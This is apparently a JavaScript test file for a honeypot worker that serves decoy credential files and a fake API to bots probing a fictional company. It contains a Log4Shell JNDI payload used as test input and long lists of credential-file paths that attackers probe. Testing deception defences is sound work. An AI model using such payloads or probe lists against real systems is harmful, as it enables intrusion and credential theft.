// More names that bots ask a made-up company for (more-names.js), and two known
// checks (exploits.js): there on such a company, and nowhere else.
import { test } from "node:test";
import assert from "node:assert/strict";
import { withLabyrinth, forget } from "../src/index.js";
import { placeNumber } from "../src/planted.js";
import { KEYS } from "../src/store.js";
import { TOKENS } from "./lint.mjs";

const PEOPLE = ["Ann", "Ben", "Cid", "Dan", "Eve"].map((name, i) => ({ name, role: i ? "Support" : "Operations" }));
const STORY = { name: "Example Co", app: "floor", people: PEOPLE, servers: [{ name: "floor-db-1", use: "Main database" }] };
console.log = () => {};
test.beforeEach(() => forget());

function firm({ company = "firm.test", on = true, off = [], releases, parts = ["api", "portal", "ci", "backup", "old"] } = {}) {
  const env = {
    LABYRINTH_SEED: "0123456789abcdef".repeat(4), LABYRINTH_KEY: "k".repeat(40), LABYRINTH_COMPANY_HOSTS: company,
    LABYRINTH_DELAY_MS: "2", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "3", LABYRINTH_NET_BURST: "100000", LABYRINTH_NET_DAY: "100000", LABYRINTH_DEEP_DAY: "100000",
    LABYRINTH_KV: { get: async (key) => (key === KEYS.sites ? { v: 1, sites: [{ host: "firm.test", name: "", at: 1, minotaur: on, api: on, names: parts.map((name) => ({ name, at: 1 })) }] } : null) },
  };
  const worker = withLabyrinth({ fetch: async () => new Response("the site", { status: 404 }) }, { story: { ...STORY, off, releases } });
  return async (path, { host = "firm.test", method, body, headers = {} } = {}) => {
    const rows = [];
    const waits = [];
    const sent = body === undefined ? undefined : typeof body === "string" ? body : JSON.stringify(body);
    const request = new Request(`https://${host}${path}`, { method: method || (sent === undefined ? "GET" : "POST"), body: sent, headers: { "cf-connecting-ip": "203.0.113.9", "user-agent": "x/1", ...(sent === undefined ? {} : { "content-type": "application/json", "content-length": String(sent.length) }), ...headers } });
    const res = await worker.fetch(request, { ...env, LABYRINTH_AE: { writeDataPoint: (row) => rows.push(row) } }, { waitUntil: (p) => waits.push(Promise.resolve(p).catch(() => {})) });
    const text = await res.text();
    await Promise.all(waits);
    return { text, status: res.status, type: res.headers.get("content-type"), json: () => JSON.parse(text), none: res.status === 404 && text === "the site", written: res.headers.get("last-modified"), place: rows.length ? rows[0].doubles[11] : 0, action: rows.length ? rows[0].blobs[19] : "" };
  };
}

const ACCOUNTS = ["firebase-adminsdk", "serviceAccountKey", "service-account-key", "service_account", "service-account", "google-service-account", "gcp-service-account", "gcloud-service-key", "vertex"].map((name) => `/${name}.json`);
const FILES = [...ACCOUNTS, "/config.js", "/api/config.js", "/.pypirc", "/git-credentials", "/.env.production.local"];
const API = ["/api", "/api/", "/api/v1", "/api/v1/", "/api/gql", "/graphql/api"];
const QUERY = { query: "{ users { nodes { id name } } }" };

test("they are there on every name of the company, and the same each time", async () => {
  const ask = firm();
  for (const path of [...FILES, ...API]) {
    const first = await ask(path);
    assert.equal(first.status, /gql|graphql/.test(path) ? 400 : 200, path);
    for (const host of ["portal.firm.test", "ci.firm.test", "backup.firm.test", "old.firm.test"]) assert.equal((await ask(path, { host })).text, first.text, `${host}${path}`);
    assert.equal((await ask(path, { method: "HEAD" })).status, first.status, path);
    for (const shape of TOKENS) assert.doesNotMatch(first.text, shape, path);
    assert.doesNotMatch(first.text, /PRIVATE KEY|private_key|googleusercontent/, path);
  }
});

test("on any other site, and where it is switched off, they are the site's own", async () => {
  for (const its of [{ company: "" }, { on: false }]) {
    const ask = firm(its);
    for (const path of [...FILES, ...API]) assert.ok((await ask(path)).none, path);
    for (const path of ["/api", "/api/gql"]) assert.ok((await ask(path, { body: QUERY })).none, path);
  }
  const [files, api] = [firm({ off: ["files"] }), firm({ off: ["api"] })];
  for (const path of FILES) assert.ok((await files(path)).none, path);
  for (const path of API) assert.ok((await api(path)).none, path);
  for (const path of ["/api", "/api/gql"]) assert.ok((await api(path, { body: QUERY })).none, path);
  for (const path of [ACCOUNTS[0], "/config.js"]) assert.doesNotMatch((await api(path)).text, /app-|\/api\/v1/, "no key for what is not there");
});

test("names that are close to them stay the site's own", async () => {
  const ask = firm();
  for (const path of ["/server", "/api/health", "/api/status", "/about", "/favicon.ico", "/robots.txt", "/sitemap.xml", "/.gitignore", "/.git/refs/stash", "/js/config.js", "/app/vertex.json", "/api/gqlx", "/apis"]) assert.ok((await ask(path)).none, path);
});

test("the GraphQL server is one and the same under every name", async () => {
  const ask = firm();
  const usual = await ask("/graphql", { body: QUERY });
  assert.ok(usual.json().data.users.nodes.length);
  for (const path of ["/api", "/api/", "/api/gql", "/graphql/api"]) {
    assert.equal((await ask(path, { body: QUERY })).text, usual.text, path);
    assert.equal((await ask(`${path}?query=${encodeURIComponent(QUERY.query)}`)).text, usual.text, path);
  }
  assert.equal((await ask("/api/gql")).text, (await ask("/graphql")).text);
  for (const method of ["PUT", "PATCH", "DELETE"]) assert.equal((await ask("/api/gql", { method, body: QUERY })).text, (await ask("/graphql", { method, body: QUERY })).text, method);
  assert.ok(Array.isArray((await ask("/api", { body: [QUERY, QUERY] })).json()));
});

test("at /api only such a question is one", async () => {
  const ask = firm();
  for (const body of [{ query: "shoes" }, { query: 5 }, { a: 1 }, [], "null", "x"]) assert.ok((await ask("/api", { body })).none, JSON.stringify(body));
  assert.ok((await ask("/api", { body: QUERY, method: "PUT" })).none);
  const attack = await ask("/api", { body: { query: "${jndi:ldap://198.51.100.1/a}" } });
  assert.deepEqual([attack.status, attack.action.includes("break-in")], [500, true]);
  assert.equal((await ask("/api")).text, (await ask("/", { host: "api.firm.test" })).text, "and without one it says what the API says of itself");
  for (const path of ["/api/v1", "/api/v1/"]) assert.equal((await ask(path)).text, (await ask("/api")).text, "so does the address that the files name");
});

test("the settings script says what the others say, and its key opens the API", async () => {
  const ask = firm();
  const read = (text) => new Function("window", `${text}; return window.__env;`)({});
  const { API_KEY, ...rest } = read((await ask("/config.js")).text);
  assert.deepEqual(rest, read((await ask("/js/env.js")).text));
  assert.equal(API_KEY, (await ask("/config.json")).json().admin_password);
  assert.equal((await ask("/api/v1/invoices")).status, 401);
  assert.equal((await ask("/api/v1/invoices", { headers: { "x-api-key": API_KEY } })).status, 200);
});

test("the settings script is no older than the version it names", async () => {
  const DAY = 86400;
  const releases = [5, 4, 3, 2, 1].map((n, i) => ({ version: `4.${i}.0`, at: Math.floor(Date.now() / 1000) - n * 3 * DAY }));
  const got = await firm({ releases })("/config.js");
  assert.match(got.text, /VERSION: "4\.4\.0"/);
  assert.ok(Date.parse(got.written) / 1000 > releases.at(-1).at, got.written);
});

test("a service account opens what it says it opens, and says where it lay", async () => {
  const ask = firm();
  const got = await ask("/serviceAccountKey.json");
  assert.equal(got.place, placeNumber("json"));
  const { type, account, client_id, client_secret, token_uri } = got.json();
  assert.deepEqual([type, account], ["authorized_user", "deploy@firm.test"]);
  assert.equal(new URL(token_uri).host, "firm.test");
  const signed = await ask(new URL(token_uri).pathname, { body: { username: client_id, password: client_secret } });
  assert.equal(signed.status, 200);
  assert.ok(signed.json().token);
});

test("a file under a second name says what the first one says", async () => {
  const ask = firm();
  assert.equal((await ask("/.pypirc")).text, (await ask("/.npmrc")).text);
  assert.equal((await ask("/git-credentials")).text, (await ask("/.git-credentials")).text);
  assert.match((await ask("/.env.production.local")).text, /^APP_ENV=production$/m);
});

// ---- settings files where the copies and the builds lie ---------------------------------------

const DOTENVS = ["/.env.1", "/.env.2", "/.env.prod.local", "/.env.staging.local", "/.environment", "/httpdocs/.env", "/config/env", "/config/environment", "/env.local"];
const JSONS = ["/twilio.json", "/anthropic.json", "/stripe-credentials.json", "/aws/env.json", "/appsettings.Local.json", "/ormconfig.json", "/runtime-config.json", "/firebase-config.dev.json", "/firebase-config.prod.json", "/env.dev.json", "/env.staging.json", "/api/v1/settings", "/api/v1/runtime-config.json"];
const SCRIPTS = ["/config.dev.js", "/config.local.js", "/env.staging.js", "/env.local.js", "/api/v1/env.js", "/api/v1/config.js"];
const OTHERS = ["/docker-compose.yaml", "/compose.yaml", "/bootstrap.yml", "/config/storage.yml", "/config/application.properties", "/wp-config.txt"];
const PLAIN = [...DOTENVS, ...JSONS, ...SCRIPTS, ...OTHERS];

test("where the copies and the builds lie, settings files are there under many names, and nothing is planted in them", async () => {
  const ask = firm();
  for (const path of PLAIN) {
    const first = await ask(path, { host: "backup.firm.test" });
    assert.equal(first.status, 200, path);
    assert.ok(first.text.length > 60, path);
    assert.equal(first.place, 0, `${path}: no marked password was shown`);
    assert.equal((await ask(path, { host: "backup.firm.test" })).text, first.text, path);
    assert.equal((await ask(path, { host: "ci.firm.test" })).text, first.text, path);
    assert.equal((await ask(path, { host: "ci.firm.test", method: "HEAD" })).status, 200, path);
    for (const shape of TOKENS) assert.doesNotMatch(first.text, shape, path);
    assert.doesNotMatch(first.text, /app-[0-9a-f]{8}|PRIVATE KEY/, path);
  }
  const at = (path) => ask(path, { host: "ci.firm.test" });
  for (const path of JSONS) assert.ok((await at(path)).json(), path);
  for (const path of DOTENVS) assert.match((await at(path)).text, /^DB_PASSWORD=/m, path);
  for (const path of SCRIPTS) assert.match((await at(path)).type, /javascript/, path);
  assert.match((await at("/compose.yaml")).text, /^services:\n {2}app:\n {4}image: floor:/m);
  // The file of a service has the fields of that service.
  const fields = { "/twilio.json": "auth_token", "/stripe-credentials.json": "webhook_secret", "/anthropic.json": "max_tokens", "/openai.json": "organization", "/sendgrid.json": "templates", "/mailgun-config.json": "domain", "/firebase-config.dev.json": "projectId", "/ormconfig.json": "entities" };
  const shapes = new Set();
  for (const [path, field] of Object.entries(fields)) {
    const { text, json, place } = await at(path);
    assert.ok(Object.hasOwn(json(), field), path);
    assert.equal(place, 0, path);
    for (const shape of TOKENS) assert.doesNotMatch(text, shape, path);
    assert.doesNotMatch(text, /\b(?:AC|SK|MG)[0-9a-f]{32}\b|\b(?:sk|pk|rk|whsec|key|SG|AIza)[-_.]?[A-Za-z0-9_-]{16,}/, `${path}: no value has the form of a real key`);
    shapes.add(Object.keys(json()).join());
  }
  assert.equal(shapes.size, Object.keys(fields).length);
  // What a file is for, it says itself.
  assert.match((await at("/.env.staging.local")).text, /^APP_ENV=staging$/m);
  assert.equal((await at("/env.dev.json")).json().env, "development");
  assert.equal((await at("/runtime-config.json")).json().env, "production");
});

test("they are on those two names alone, and not where files are switched off", async () => {
  const ask = firm();
  for (const path of PLAIN) for (const host of ["firm.test", "portal.firm.test", "old.firm.test"]) assert.ok((await ask(path, { host })).status === 404, `${host}${path}`);
  for (const its of [{ company: "" }, { on: false }, { off: ["files"] }]) {
    const other = firm(its);
    for (const path of PLAIN) for (const host of ["backup.firm.test", "ci.firm.test"]) assert.equal((await other(path, { host })).status, 404, `${JSON.stringify(its)} ${host}${path}`);
  }
});

test("names that are close to those, and what other programs have, stay not found there", async () => {
  const ask = firm();
  for (const path of ["/asset-manifest.json", "/ngsw.json", "/package.json", "/httpd.conf", "/yarn.lock", "/Dockerfile", "/environment", "/.env.nothing-like-it", "/some/.env.2x", "/environment.json", "/compose.txt", "/appsettings", "/config.dev.jsx", "/favicon", "/about"]) assert.equal((await ask(path, { host: "backup.firm.test" })).status, 404, path);
});

test("files that were bait there before keep what they had", async () => {
  const ask = firm();
  for (const path of ["/.env", "/.env.local", "/config.json", "/api/runtime-config.json", "/config.js"]) assert.ok((await ask(path, { host: "backup.firm.test" })).place > 0, path);
});
